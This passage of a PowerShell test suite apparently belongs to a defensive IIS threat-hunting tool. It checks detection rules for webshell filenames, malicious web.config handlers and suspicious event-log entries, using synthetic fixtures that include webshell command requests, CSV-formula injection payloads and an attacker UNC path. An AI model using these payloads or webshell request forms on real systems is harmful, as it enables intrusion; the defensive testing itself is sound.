    Assert-True ($fieldEffectRules.Rule -contains 'FILE-FIELDEFFECT-WEBSHELL-PATTERN') 'Field Effect webshell name in selected web root'
    Assert-True (@(Get-NemesFileRule (Get-Item $fieldEffectWebshell) $false ([datetime]::UtcNow.AddYears(1)) $iocs).Count -eq 0) 'Field Effect webshell name outside web roots is not flagged'
    $nmsOutput = Join-Path $fieldEffectRoot 'nmsA1B2C3.txt'
    'Synthetic output' | Set-Content $nmsOutput
    Assert-True (@(Get-NemesFileRule (Get-Item $nmsOutput) $true $since $iocs |
            Where-Object Rule -eq 'FILE-HARFANGLAB-NMS-OUTPUT').Count -eq 1) 'HarfangLab nms<hex>.txt web-root output pattern'
    Assert-True (@(Get-NemesFileRule (Get-Item $nmsOutput) $false $since $iocs |
            Where-Object Rule -eq 'FILE-HARFANGLAB-NMS-OUTPUT').Count -eq 0) 'HarfangLab nms output pattern is web-root scoped'
    $windowsTemp = Join-Path $temporary 'Windows\Temp'
    $null = New-Item -ItemType Directory -Path $windowsTemp -Force
    $sophosTempFile = Join-Path $windowsTemp 'o_ABC!$1.txt'
    '' | Set-Content $sophosTempFile
    Assert-True (@(Get-NemesFileRule (Get-Item $sophosTempFile) $false $since $iocs | Where-Object Indicator -eq 'o_*').Count -eq 1) 'Sophos six-character TEMP filename pattern'
    $wrongLengthFile = Join-Path $windowsTemp 'o_ABC1234.txt'
    '' | Set-Content $wrongLengthFile
    Assert-True (@(Get-NemesFileRule (Get-Item $wrongLengthFile) $false $since $iocs | Where-Object Indicator -eq 'o_*').Count -eq 0) 'Sophos TEMP pattern requires exactly six characters'
    foreach ($shellName in @('fm_ab12ff.aspx', 'Core_v12345.aspx')) {
        $shellPath = Join-Path $fieldEffectRoot $shellName
        'Synthetic test content' | Set-Content $shellPath
        Assert-True (@(Get-NemesFileRule (Get-Item $shellPath) $true $since $iocs).Rule -contains 'FILE-SENTINELONE-WEBSHELL-PATTERN') "SentinelOne filename pattern $shellName"
    }
    foreach ($webshellName in @('_vti_a1b2c3.aspx', 'fm_ab12ff.aspx', 'Core_v12345.aspx')) {
        $webshellPath = Join-Path $fieldEffectRoot $webshellName
        '' | Set-Content $webshellPath
        Assert-True (@(Get-NemesFileRule (Get-Item $webshellPath) $true $since $iocs).Rule -contains 'FILE-SENTINELONE-WEBSHELL-PATTERN') "Named webshell pattern under web root: $webshellName"
        Assert-True (@(Get-NemesFileRule (Get-Item $webshellPath) $false $since $iocs |
            Where-Object Rule -eq 'FILE-SENTINELONE-WEBSHELL-PATTERN').Count -eq 0) "Named webshell pattern outside web root is ignored: $webshellName"
    }
    $elasticWebshell = Join-Path $fieldEffectRoot 'settings_prod_demo.aspx'
    '' | Set-Content $elasticWebshell
    Assert-True (@(Get-NemesFileRule (Get-Item $elasticWebshell) $true $since $iocs | Where-Object Indicator -eq 'settings_prod_*.aspx').Count -eq 1) 'Elastic webshell filename within selected web root'
    Assert-True (@(Get-NemesFileRule (Get-Item $elasticWebshell) $false $since $iocs | Where-Object Indicator -eq 'settings_prod_*.aspx').Count -eq 0) 'Elastic webshell filename does not match outside a selected web root'
    $elasticEmptySuffix = Join-Path $fieldEffectRoot 'settings_prod_.aspx'
    '' | Set-Content $elasticEmptySuffix
    Assert-True (@(Get-NemesFileRule (Get-Item $elasticEmptySuffix) $true $since $iocs | Where-Object Indicator -eq 'settings_prod_*.aspx').Count -eq 0) 'Elastic webshell filename requires nonempty suffix'
    $startupCache = Join-Path $aspTemp 'preStartInitList.web'
    'Synthetic startup registration' | Set-Content $startupCache
    Assert-True (@(Get-NemesFileRule (Get-Item $startupCache) $false $since $iocs).Rule -contains 'FILE-ASPNET-STARTUP-REGISTRATION') 'Unit 42 startup registration in ASP.NET cache'
    $exfilTemp = Join-Path $temporary 'Temp'
    $null = New-Item -ItemType Directory -Path $exfilTemp -Force
    $exfilFile = Join-Path $exfilTemp 'nemesis_part_01.txt'
    'Synthetic partial' | Set-Content $exfilFile
    Assert-True (@(Get-NemesFileRule (Get-Item $exfilFile) $false $since $iocs | Where-Object Indicator -eq 'nemesis_part_*.txt').Count -eq 1) 'HarfangLab numeric exfil filename is TEMP-scoped'
    # The test directory itself can be under Windows' Temp, so use a synthetic path
    # rooted outside that tree without writing anywhere outside the test directory.
    $outsidePath = [System.IO.Path]::Combine([System.IO.Path]::GetPathRoot($temporary), 'nemesiis-test-outside-temp', 'nemesis_part_01.txt')
    $exfilOutside = [System.IO.FileInfo]::new($outsidePath)
    Assert-True ($exfilOutside.FullName -notmatch '(?i)[\\/]Temp[\\/]') 'Synthetic outside path does not contain a TEMP directory'
    Assert-True (@(Get-NemesFileRule $exfilOutside $false $since $iocs | Where-Object Indicator -eq 'nemesis_part_*.txt').Count -eq 0) 'Exfil filename outside TEMP is not flagged'
    $sorry = Join-Path $temporary 'database.sorry'
    'x' | Set-Content $sorry
    $sorryRule = @(Get-NemesFileRule (Get-Item $sorry) $false $since $iocs | Where-Object Indicator -eq '.sorry')
    Assert-True ($sorryRule.Count -eq 1 -and $sorryRule[0].Severity -eq 'High') '.sorry ransomware extension'
    $markerFile = Join-Path $temporary 'DeviceHealth_marker_a1b2.txt'
    'x' | Set-Content $markerFile
    Assert-True (@(Get-NemesFileRule (Get-Item $markerFile) $false $since $iocs | Where-Object Indicator -eq 'DeviceHealth_marker_*.txt').Count -eq 1) 'DeviceHealth marker filename pattern'
    $deviceHealth = Join-Path $temporary 'DeviceHealth_a1b2'
    $null = New-Item -ItemType Directory -Path $deviceHealth
    $project = Join-Path $deviceHealth 'project.xml'
    'x' | Set-Content $project
    $deviceHealthPattern = Join-Path $temporary 'DeviceHealth_*'
    $directoryPattern = [pscustomobject]@{ type = 'directory_pattern'; value = $deviceHealthPattern; source_id = 'huntress'; confidence = 'correlation' }
    Assert-True (@(Get-NemesFileRule (Get-Item $project) $false $since @($directoryPattern) | Where-Object Indicator -eq $deviceHealthPattern).Count -eq 1) 'DeviceHealth staging directory pattern'
    $hiddenShell = Join-Path $temporary 'z213807ede9.aspx'
    'x' | Set-Content $hiddenShell
    $hiddenItem = Get-Item $hiddenShell
    $hiddenItem.Attributes = $hiddenItem.Attributes -bor [System.IO.FileAttributes]::Hidden
    $hiddenItem.Refresh()
    if ($hiddenItem.Attributes -band [System.IO.FileAttributes]::Hidden) {
        Assert-True (@(Get-NemesFileRule $hiddenItem $true $since $iocs).Rule -contains 'FILE-HIDDEN-WEB') 'Hidden page in web root'
    }
    $plainShell = Join-Path $temporary 'plain.aspx'
    'x' | Set-Content $plainShell
    Assert-True (@(Get-NemesFileRule (Get-Item $plainShell) $true $since $iocs).Rule -notcontains 'FILE-HIDDEN-WEB') 'Visible page is not reported as hidden'
    $maliciousConfig = @'
<configuration><system.web><compilation><buildProviders>
  <add extension=".q7x" type="System.Web.Compilation.PageBuildProvider" />
</buildProviders></compilation></system.web>
<system.webServer><handlers>
  <add name="q7x" path="*.q7x" verb="*" type="System.Web.UI.PageHandlerFactory" />
  <add name="odd" verb="*" type="System.Web.UI.PageHandlerFactory" path="*.zz9" />
</handlers></system.webServer></configuration>
'@
    $extensions = @(Get-NemesWebConfigPageExtension $maliciousConfig)
    Assert-True ($extensions.Count -eq 2 -and $extensions -contains 'q7x' -and $extensions -contains 'zz9') 'web.config non-standard page extensions, attribute order independent'
    $normalConfig = '<handlers><add name="aspx" path="*.aspx" verb="*" type="System.Web.UI.PageHandlerFactory" /><add path="*.axd" type="System.Web.Handlers.AssemblyResourceLoader" /></handlers><buildProviders><add extension=".aspx" type="System.Web.Compilation.PageBuildProvider" /></buildProviders>'
    Assert-True (@(Get-NemesWebConfigPageExtension $normalConfig).Count -eq 0) 'Standard web.config page handlers are not flagged'
    Assert-True (@(Get-NemesWebConfigPageExtension '<add path="*.q7x" type="System.Web.StaticFileHandler" />').Count -eq 0) 'Non-page handler for an odd extension is not flagged'
    Assert-True (@(Test-NemesRequest '/uploads/a.aspx?p=s3cret&c=whoami') -contains 'IIS-WEBSHELL-REQUEST') 'Webshell password and command parameters'
    Assert-True (@(Test-NemesRequest '/uploads/a.aspx?c=mk&p=x') -contains 'IIS-WEBSHELL-REQUEST') 'Webshell parameters in any order'
    Assert-True (@(Test-NemesRequest '/search.aspx?c=whoami').Count -eq 0) 'Command parameter without password is not flagged'
    Assert-True (@(Test-NemesRequest '/app/z1.q7x?') -contains 'IIS-WEBSHELL-REQUEST') 'Request to .q7x page'
    Assert-True (@(Test-NemesRequest '/catalog/c=hostname?p=1&c=hosts').Count -eq 0) 'Similar but different command values are not flagged'
    $nem = Join-Path $temporary 'nem_0a1b2c3d.txt'
    '' | Set-Content $nem
    Assert-True (@(Get-NemesFileRule (Get-Item $nem) $false $since $iocs).Rule -contains 'FILE-OUTPUT-PIVOT') 'Sophos nem_ output file'
    $shown = @()
    if (-not $onWindows) { $shown = @(& (Join-Path $root 'Invoke-NemesIISHunt.ps1') -ShowIndicators) }
    Assert-True ($onWindows -or $shown.Count -eq $iocs.Count) 'Indicator-only mode works without Windows or live checks'
    Assert-Throws { ConvertFrom-NemesEventXml '<!DOCTYPE e [<!ENTITY x "y">]><Event><EventData><Data Name="a">&x;</Data></EventData></Event>' } 'Reject DTDs in event XML'
    Assert-True ((ConvertTo-NemesCsvSafeValue '=HYPERLINK("http://example.invalid","x")') -eq '''=HYPERLINK("http://example.invalid","x")') 'Neutralise formula cell'
    foreach ($prefix in '+', '-', '@', "`t", "`r", [string][char]0xFF1D) {
        Assert-True ((ConvertTo-NemesCsvSafeValue ($prefix + 'x')).StartsWith("'")) "Neutralise CSV prefix code $([int][char]$prefix)"
    }
    Assert-True ((ConvertTo-NemesCsvSafeValue 'C:\inetpub\logs') -eq 'C:\inetpub\logs') 'Ordinary CSV value unchanged'
    Assert-True ((ConvertTo-NemesCsvSafeValue $null) -eq '') 'Null CSV value'
    $csvPath = Join-Path $temporary 'safe.csv'
    [pscustomobject]@{ Evidence = '=cmd|'' /c calc''!A1'; Count = 3 } | ConvertTo-NemesCsvSafeRecord |
        Export-Csv -LiteralPath $csvPath
    $csvRow = Import-Csv -LiteralPath $csvPath
    Assert-True ($csvRow.Evidence.StartsWith("'=") -and $csvRow.Count -eq '3') 'CSV record export is neutralised'

    # Exercise collector helpers without invoking any Windows live commands.
    $tokens = $null; $parseErrors = $null
    $ast = [System.Management.Automation.Language.Parser]::ParseFile(
        (Join-Path $root 'Invoke-NemesIISHunt.ps1'), [ref]$tokens, [ref]$parseErrors)
    foreach ($definition in $ast.FindAll({
        param($node)
        $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $node.Name -in @('Get-EvidenceFile', 'Read-LocalXml', 'Read-EventSource', 'Get-PathSyntaxProblem',
                'Get-PathChain', 'Get-UnsafeDirectoryReason', 'Format-Sid', 'Get-AclProblem')
    }, $false)) {
        . ([scriptblock]::Create($definition.Extent.Text))
    }
    foreach ($safePath in 'C:\inetpub\logs\LogFiles', 'D:\Sites\Portal\', 'C:\') {
        Assert-True ($null -eq (Get-PathSyntaxProblem $safePath)) "Accept local path $safePath"
    }
    foreach ($unsafePath in '\\attacker\share\logs', '\\?\C:\inetpub', '\\.\pipe\x', 'logs', 'C:\a\..\b',
        'C:\inetpub\%LOGROOT%', 'C:\file.txt:stream', 'C:/inetpub', '', 'C:\a\.\b') {
        Assert-True ($null -ne (Get-PathSyntaxProblem $unsafePath)) "Reject path '$unsafePath'"
    }
    Assert-True ((@(Get-PathChain 'C:\a\b') -join '|') -eq 'C:\|C:\a|C:\a\b') 'Path component chain'
    Assert-True ((@(Get-PathChain 'C:\') -join '|') -eq 'C:\') 'Drive root chain'

    $trusted = @('S-1-5-18', 'S-1-5-32-544', 'S-1-5-21-1-2-3-1001')
    function New-TestRule {
        param([string]$Sid, [long]$Rights, [string]$Type = 'Allow', [int]$Propagation = 0)
        [pscustomobject]@{ AccessControlType = $Type; PropagationFlags = $Propagation; FileSystemRights = $Rights
            IdentityReference = [pscustomobject]@{ Value = $Sid } }
    }
    function Get-Acl {
        param([string]$LiteralPath)
        $acl = [pscustomobject]@{ Owner = $script:testOwner; Rules = $script:testRules }
        $acl | Add-Member -MemberType ScriptMethod -Name GetOwner -Value { param($type) [pscustomobject]@{ Value = $this.Owner } }
        $acl | Add-Member -MemberType ScriptMethod -Name GetAccessRules -Value { param($a, $b, $type) $this.Rules }
        $acl
    }
    $objectMask = 0x2 -bor 0x4 -bor 0x10 -bor 0x40 -bor 0x10000 -bor 0x40000 -bor 0x80000 -bor 0x10000000 -bor 0x40000000
    $rootMask = 0x40 -bor 0x40000 -bor 0x80000 -bor 0x10000000
    $script:testOwner = 'S-1-5-32-544'
    $script:testRules = @((New-TestRule 'S-1-5-18' 0x1F01FF), (New-TestRule 'S-1-5-32-545' 0x1200A9))
    Assert-True (@(Get-AclProblem 'C:\tool' $objectMask $trusted).Count -eq 0) 'Admin-only ACL with read-only Users is trusted'
    $script:testRules = @(New-TestRule 'S-1-5-11' 0x1301BF)
    Assert-True (@(Get-AclProblem 'C:\tool' $objectMask $trusted).Count -eq 1) 'Authenticated Users Modify is rejected'
    $script:testRules = @(New-TestRule 'S-1-1-0' 0x40000000)
    Assert-True (@(Get-AclProblem 'C:\tool' $objectMask $trusted).Count -eq 1) 'Generic write is rejected'
    $script:testRules = @(New-TestRule 'S-1-5-11' 0x1301BF -Propagation 2)
    Assert-True (@(Get-AclProblem 'C:\tool' $objectMask $trusted).Count -eq 0) 'Inherit-only ACE does not apply to the object'
    $script:testRules = @(New-TestRule 'S-1-5-11' 0x1301BF -Type 'Deny')
    Assert-True (@(Get-AclProblem 'C:\tool' $objectMask $trusted).Count -eq 0) 'Deny ACE grants nothing'
    $script:testRules = @(New-TestRule 'S-1-5-11' 0x4)
    Assert-True (@(Get-AclProblem 'C:\' $rootMask $trusted).Count -eq 0) 'Create-folder right on drive root is tolerated'
    $script:testRules = @(New-TestRule 'S-1-5-11' 0x40)
    Assert-True (@(Get-AclProblem 'C:\' $rootMask $trusted).Count -eq 1) 'Delete-child right on an ancestor is rejected'
    $script:testOwner = 'S-1-5-20'; $script:testRules = @()
    Assert-True (@(Get-AclProblem 'C:\tool' $objectMask $trusted).Count -eq 1) 'Untrusted owner is rejected'
    $script:testOwner = 'S-1-5-21-1-2-3-1001'
    Assert-True (@(Get-AclProblem 'C:\tool' $objectMask $trusted).Count -eq 0) 'Current user owner is trusted'
    Remove-Item function:Get-Acl

    if ($onWindows) {
        $tool = Join-Path $temporary 'tool'
        $null = New-Item -ItemType Directory -Path $tool
        $lockedAcl = [System.Security.AccessControl.DirectorySecurity]::new()
        $lockedAcl.SetAccessRuleProtection($true, $false)
        foreach ($sid in @('S-1-5-18', 'S-1-5-32-544', [Security.Principal.WindowsIdentity]::GetCurrent().User.Value)) {
            $lockedAcl.AddAccessRule([System.Security.AccessControl.FileSystemAccessRule]::new(
                [System.Security.Principal.SecurityIdentifier]::new($sid), 'FullControl', 'ContainerInherit, ObjectInherit', 'None', 'Allow'))
        }
        Set-Acl -LiteralPath $tool -AclObject $lockedAcl
        # Items created after locking inherit the administrator-only ACL.
        $null = New-Item -ItemType Directory -Path (Join-Path $tool 'indicators')
        Copy-Item (Join-Path $root 'Invoke-NemesIISHunt.ps1'), (Join-Path $root 'NemesIIS.Hunting.psm1') $tool
        Copy-Item (Join-Path $root 'indicators/iocs.csv') (Join-Path $tool 'indicators')
        Assert-True (@(& (Join-Path $tool 'Invoke-NemesIISHunt.ps1') -ShowIndicators).Count -eq $iocs.Count) 'Windows: administrator-only tool location is accepted'
        Assert-True ($null -eq (Get-UnsafeDirectoryReason $tool)) 'Windows: plain local directory accepted'
        $junction = Join-Path $temporary 'junction'
        $null = New-Item -ItemType Junction -Path $junction -Target $tool
        Assert-True ((Get-UnsafeDirectoryReason $junction) -like 'Reparse point*') 'Windows: junction rejected'
        Assert-True ((Get-UnsafeDirectoryReason (Join-Path $junction 'indicators')) -like 'Reparse point*') 'Windows: junction as intermediate component rejected'
        Assert-True ((Get-UnsafeDirectoryReason (Join-Path $tool 'missing')) -like 'Directory missing*') 'Windows: missing directory reported'
        $openAcl = Get-Acl -LiteralPath $tool
        $openAcl.AddAccessRule([System.Security.AccessControl.FileSystemAccessRule]::new(
            [System.Security.Principal.SecurityIdentifier]::new('S-1-1-0'), 'Modify', 'ContainerInherit, ObjectInherit', 'None', 'Allow'))
        Set-Acl -LiteralPath $tool -AclObject $openAcl
        $refused = $false
        try { & (Join-Path $tool 'Invoke-NemesIISHunt.ps1') -ShowIndicators | Out-Null }
        catch { $refused = $_.Exception.Message -like 'Refusing to run*' }
        Assert-True $refused 'Windows: Everyone-writable tool location is refused before module import'
    }
    else {
        # Non-Windows paths are not drive paths; substitute only existence for the Windows-specific check.
        function Get-UnsafeDirectoryReason {
            param([string]$Path)
            if (Test-Path -LiteralPath $Path -PathType Container) { return $null }
            return 'Directory missing or inaccessible'
        }
    }
    $script:gaps = [System.Collections.Generic.List[object]]::new()
    $script:collectorFindings = [System.Collections.Generic.List[object]]::new()
    function Add-Gap {
        param([string]$Location, [string]$Message)
        $script:gaps.Add([pscustomobject]@{ Location = $Location; Message = $Message })
    }
    function Add-Finding {
        param([string]$Rule, [string]$Location, [string]$Evidence, [string]$Severity = 'Warning',
            [string]$TimeUtc = '', [string]$Indicator = '', [string]$SourceId = '')
        $script:collectorFindings.Add([pscustomobject]@{ Rule = $Rule; Location = $Location; Evidence = $Evidence; TimeUtc = $TimeUtc; Severity = $Severity; SourceId = $SourceId })
    }
    function Find-TextIoc {
        param([string]$Text, [string]$Location, [string]$TimeUtc = '')
        foreach ($ioc in @(Find-NemesTextIndicator $Text $iocs)) {
            Add-Finding 'REPORTED-INDICATOR' $Location $Text -Indicator $ioc.value -TimeUtc $TimeUtc
        }
    }
    $tree = Join-Path $temporary 'tree'
    $null = New-Item -ItemType Directory -Path $tree
    foreach ($name in 'a.txt', 'b.txt', 'c.txt') { 'benign' | Set-Content (Join-Path $tree $name) }
    $enumerated = @(Get-EvidenceFile $tree 2)
    Assert-True ($enumerated.Count -eq 2) 'Collector file enumeration respects exact cap'
    Assert-True ($script:gaps.Count -eq 1 -and $script:gaps[0].Message -like '*limit 2*') 'File cap explicitly reported'
    $script:gaps.Clear()
    Assert-True (@(Get-EvidenceFile $tree 3).Count -eq 3) 'Exactly at file cap is not truncated'
    Assert-True ($script:gaps.Count -eq 0) 'No false truncation at exact cap'
    $null = Get-EvidenceFile (Join-Path $tree 'missing') 3
    Assert-True ($script:gaps.Count -eq 1) 'Missing directory explicitly reported'
    $xmlPath = Join-Path $temporary 'config.xml'
    '<configuration><site name="Synthetic" /></configuration>' | Set-Content $xmlPath
    Assert-True ((Read-LocalXml $xmlPath).configuration.site.name -eq 'Synthetic') 'Local XML configuration reading'
    '<!DOCTYPE test [<!ENTITY x "test">]><test>&x;</test>' | Set-Content $xmlPath
    Assert-Throws { Read-LocalXml $xmlPath } 'Reject DTDs in local configuration'
    $script:eventFixtures = @(
        [pscustomobject]@{
            Id = 4688; RecordId = 12; TimeCreated = $since.AddHours(2)
            RawXml = '<Event><EventData><Data Name="NewProcessName">C:\Windows\cmd.exe</Data><Data Name="ParentProcessName">C:\Windows\inetsrv\w3wp.exe</Data><Data Name="CommandLine">cmd /c echo NEMESIIS-RCE:test</Data></EventData></Event>'
        }
        [pscustomobject]@{
            Id = 4663; RecordId = 11; TimeCreated = $since.AddHours(1)
            RawXml = '<Event><EventData><Data Name="ProcessName">C:\Windows\inetsrv\w3wp.exe</Data><Data Name="ObjectName">C:\Windows\WinSxS\component\default.aspx</Data><Data Name="AccessMask">0x1</Data></EventData></Event>'
        }
    )
    foreach ($event in $script:eventFixtures) { $event | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.RawXml } }
    function Get-WinEvent {
        [CmdletBinding()]
        param([string]$ListLog, [string]$LogName, [switch]$Oldest, [int]$MaxEvents, [hashtable]$FilterHashtable)
        if ($ListLog) { return [pscustomobject]@{ IsEnabled = $true } }
        if ($Oldest) { return [pscustomobject]@{ TimeCreated = $since.AddDays(-1) } }
        $script:eventFixtures | Where-Object { $_.Id -in $FilterHashtable.Id } | Select-Object -First $MaxEvents
    }
    $Since = $since; $Until = $until; $MaxEventsPerLog = 10
    $script:sectionCount = 0; $script:gaps.Clear()
    Read-EventSource 'Synthetic-Security' @(4688, 4663)
    Assert-True ($script:collectorFindings.Rule -contains 'IIS-SUSPICIOUS-CHILD') 'Collector maps Security 4688 parent fields'
    Assert-True ($script:collectorFindings.Rule -contains 'IIS-WINSXS-ACCESS') 'Collector maps Security 4663 access fields'
    Assert-True ($script:collectorFindings.Location -contains 'Synthetic-Security/12') 'Collector preserves event record ID'
    Assert-True ($script:sectionCount -eq 2) 'Collector counts matching events'
    Assert-True ($script:gaps.Count -eq 1) 'Readable channel still discloses audit-configuration uncertainty'
    $MaxEventsPerLog = 1; $script:sectionCount = 0; $script:gaps.Clear(); $script:collectorFindings.Clear()
    Read-EventSource 'Synthetic-Security' @(4688, 4663)
    Assert-True ($script:collectorFindings.Rule -notcontains 'IIS-WINSXS-ACCESS') 'Event cap omits older matching event'
    Assert-True (@($script:gaps | Where-Object Message -like '*older matching events omitted*').Count -eq 1) 'Event cap explicitly reported'
    $readXml = '<Event><EventData><Data Name="ProcessName">C:\Windows\System32\inetsrv\w3wp.exe</Data><Data Name="ObjectName">C:\Windows\WinSxS\amd64_aspnet_webadmin_component\default.aspx</Data><Data Name="AccessList">%%4416 %%4417</Data><Data Name="AccessMask">0x3</Data></EventData></Event>'
    $script:eventFixtures = @(
        [pscustomobject]@{ Id = 4663; RecordId = 21; TimeCreated = $since.AddHours(1); RawXml = $readXml }
        [pscustomobject]@{ Id = 4663; RecordId = 22; TimeCreated = $since.AddHours(1); RawXml = $readXml.Replace('%%4416 %%4417', '%%4417') }
        [pscustomobject]@{ Id = 4663; RecordId = 23; TimeCreated = $since.AddHours(1); RawXml = $readXml.Replace('%%4416 %%4417', '%%44160') }
        [pscustomobject]@{ Id = 4663; RecordId = 24; TimeCreated = $since.AddHours(1); RawXml = $readXml.Replace('amd64_aspnet_webadmin_component', 'other_component') }
        [pscustomobject]@{ Id = 4663; RecordId = 25; TimeCreated = $since.AddHours(1); RawXml = $readXml.Replace('w3wp.exe', 'other.exe') }
        [pscustomobject]@{ Id = 4663; RecordId = 26; TimeCreated = $since.AddHours(1); RawXml = $readXml.Replace('default.aspx', 'other.aspx') }
        [pscustomobject]@{ Id = 4663; RecordId = 27; TimeCreated = $since.AddHours(1); RawXml = $readXml.Replace('<Data Name="AccessList">%%4416 %%4417</Data>', '') }
    )
    foreach ($event in $script:eventFixtures) { $event | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.RawXml } }
    $MaxEventsPerLog = 10; $script:sectionCount = 0; $script:gaps.Clear(); $script:collectorFindings.Clear()
    Read-EventSource 'Synthetic-Security' @(4663)
    $reads = @($script:collectorFindings | Where-Object Rule -eq 'IIS-WINSXS-WEBADMIN-READ')
    Assert-True ($reads.Count -eq 1 -and $reads[0].Location -eq 'Synthetic-Security/21') 'ReadData match accepts combined access rights only with the carrier and IIS worker'
    Assert-True ($reads[0].Severity -eq 'High' -and $reads[0].SourceId -eq 'huntress-sigma' -and $reads[0].Evidence -like '*AccessMask=0x3*') 'Carrier finding preserves severity provenance and combined mask'
    Assert-True (@($script:collectorFindings | Where-Object Rule -eq 'IIS-WINSXS-ACCESS').Count -eq 4) 'Broad pivot retains non-ReadData and missing-field events without promoting them'
    $aspnetEvent = [pscustomobject]@{
        Id = 1309; RecordId = 77; TimeCreated = $since.AddHours(3)
        RawXml = '<Event><EventData><Data>3005</Data><Data>An unhandled exception has occurred.</Data><Data>/(X(A))/:%E2%80%9D,1)%E2%80%A8Shared%20Sub%20New/.../Windows/WinSxS/c/default.aspx</Data><Data>Cannot use a leading .. to exit above the top directory.</Data></EventData></Event>'
    }
    $aspnetEvent | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.RawXml }
    $script:eventFixtures = @($aspnetEvent)
    $MaxEventsPerLog = 10; $script:sectionCount = 0; $script:gaps.Clear(); $script:collectorFindings.Clear()
    Read-EventSource 'Synthetic-Application' @(1309)
    Assert-True ($script:collectorFindings.Rule -contains 'ASPNET-1309-TRAVERSAL') 'Collector flags ASP.NET 1309 traversal error'
    Assert-True ($script:collectorFindings.Rule -contains 'IIS-REQUEST-INJECTION') 'Collector applies request predicate to 1309 URL data'
    $bugcheckEvents = @(
        [pscustomobject]@{ Id = 1001; RecordId = 55; TimeCreated = $since.AddHours(5)
            RawXml = '<Event><EventData><Data Name="param1">0x0000003b (0x00000000c0000005, 0xfffff80123456789, 0x0, 0x0)</Data><Data Name="param2">C:\Windows\MEMORY.DMP</Data></EventData></Event>' }
        [pscustomobject]@{ Id = 1001; RecordId = 56; TimeCreated = $since.AddHours(6)
            RawXml = '<Event><EventData><Data Name="param1">0x000000d1 (0x0, 0x2, 0x0, 0x0)</Data></EventData></Event>' }
    )
    foreach ($event in $bugcheckEvents) { $event | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.RawXml } }
    $script:eventFixtures = $bugcheckEvents
    $script:sectionCount = 0; $script:gaps.Clear(); $script:collectorFindings.Clear()
    Read-EventSource 'System' @(1001)
    Assert-True (@($script:collectorFindings | Where-Object { $_.Rule -eq 'IIS2BLEED-BUGCHECK' -and $_.Location -eq 'System/55' }).Count -eq 1) 'Bugcheck 0x3B flagged as IIS2Bleed lead'
    Assert-True (@($script:collectorFindings | Where-Object { $_.Location -eq 'System/56' }).Count -eq 0) 'Unrelated bugcheck code is not flagged'
    Assert-True (@($script:gaps).Count -eq 1) 'Successful read with no error records adds only the audit-coverage gap'
    function Get-WinEvent {
        [CmdletBinding()]
        param([string]$ListLog, [string]$LogName, [switch]$Oldest, [int]$MaxEvents, [hashtable]$FilterHashtable)
        if ($ListLog) { return [pscustomobject]@{ IsEnabled = $true } }
        if ($Oldest) { return [pscustomobject]@{ TimeCreated = $since.AddDays(-1) } }
        Write-Error -Message 'No events were found that match the specified selection criteria.' -ErrorId 'NoMatchingEventsFound'
        Write-Error -Message 'Synthetic channel read failure' -ErrorId 'SyntheticReadFailure'
    }
    $script:sectionCount = 0; $script:gaps.Clear(); $script:collectorFindings.Clear()
    Read-EventSource 'Synthetic-Errors' @(1)
    Assert-True (@($script:gaps | Where-Object Message -eq 'Synthetic channel read failure').Count -eq 1) 'Read error becomes a coverage gap'
    Assert-True (@($script:gaps | Where-Object Message -like 'No events were found*').Count -eq 0) 'No-matching-events is not a coverage gap'
    $loadEvents = @(
        [pscustomobject]@{ Id = 7; RecordId = 90; TimeCreated = $since.AddHours(4)
            RawXml = '<Event><EventData><Data Name="Image">C:\Windows\System32\inetsrv\w3wp.exe</Data><Data Name="ImageLoaded">C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\a\b\App_Web_default.aspx.1d048950.bdd2djhb.dll</Data><Data Name="Hashes">SHA256=00</Data></EventData></Event>' }
        [pscustomobject]@{ Id = 7; RecordId = 91; TimeCreated = $since.AddHours(4)
            RawXml = '<Event><EventData><Data Name="Image">C:\Windows\System32\inetsrv\w3wp.exe</Data><Data Name="ImageLoaded">C:\Users\Public\Music\sspicli.dll</Data><Data Name="Signed">false</Data><Data Name="Hashes">SHA1=FFA12DB770EF4887CE6E2069B7556A895AF40C28</Data></EventData></Event>' }
    )
    foreach ($event in $loadEvents) { $event | Add-Member -MemberType ScriptMethod -Name ToXml -Value { $this.RawXml } }
    $script:eventFixtures = $loadEvents
    function Get-WinEvent {
        [CmdletBinding()]
        param([string]$ListLog, [string]$LogName, [switch]$Oldest, [int]$MaxEvents, [hashtable]$FilterHashtable, [string]$FilterXPath)
        if ($ListLog) { return [pscustomobject]@{ IsEnabled = $true } }
        if ($Oldest) { return [pscustomobject]@{ TimeCreated = $since.AddDays(-1) } }
        $script:lastXPath = $FilterXPath
        $script:eventFixtures | Select-Object -First $MaxEvents
    }
    $script:AppWebLoads = @{}
    $script:sectionCount = 0; $script:gaps.Clear(); $script:collectorFindings.Clear()
    Read-EventSource 'Synthetic-Sysmon' @(7) -OnlyImages @('C:\Windows\System32\inetsrv\w3wp.exe', 'C:\Windows\SysWOW64\inetsrv\w3wp.exe')
    Assert-True ($script:lastXPath.Contains('EventID=7') -and $script:lastXPath.Contains("Data[@Name='Image']='C:\Windows\System32\inetsrv\w3wp.exe' or Data[@Name='Image']='C:\Windows\SysWOW64\inetsrv\w3wp.exe'")) 'Sysmon 7 query filters on IIS worker images'
    Assert-True ($script:lastXPath.Contains("@SystemTime>='2026-12-08T00:00:00.0000000Z'")) 'Sysmon 7 query keeps the UTC time window'
    Assert-True ($script:AppWebLoads.ContainsKey('app_web_default.aspx.1d048950.bdd2djhb') -and
        @($script:AppWebLoads['app_web_default.aspx.1d048950.bdd2djhb'] | Where-Object { $_ -like '*Synthetic-Sysmon/90' }).Count -eq 1) 'Sysmon 7 App_Web load recorded with event location for .compiled correlation'
    Assert-True (@($script:collectorFindings | Where-Object Rule -eq 'IIS-STAGING-MODULE-LOAD').Count -eq 1) 'Sysmon 7 staging-directory load is a finding'
    Assert-True (@($script:collectorFindings | Where-Object Rule -eq 'REPORTED-INDICATOR').Count -eq 1) 'Sysmon 7 SHA-1 hash matched against register'
    Assert-True (@($script:collectorFindings | Where-Object Location -eq 'Synthetic-Sysmon/90').Count -eq 0) 'Ordinary App_Web load is not reported on its own'
    Write-Host "PASS: $script:passed assertions. Synthetic tests only; Windows live collection requires separate validation."
}
finally {
    # Remove the junction itself first so recursive deletion never traverses it.
    $junctionPath = Join-Path $temporary 'junction'
    if (Test-Path -LiteralPath $junctionPath) { [System.IO.Directory]::Delete($junctionPath) }
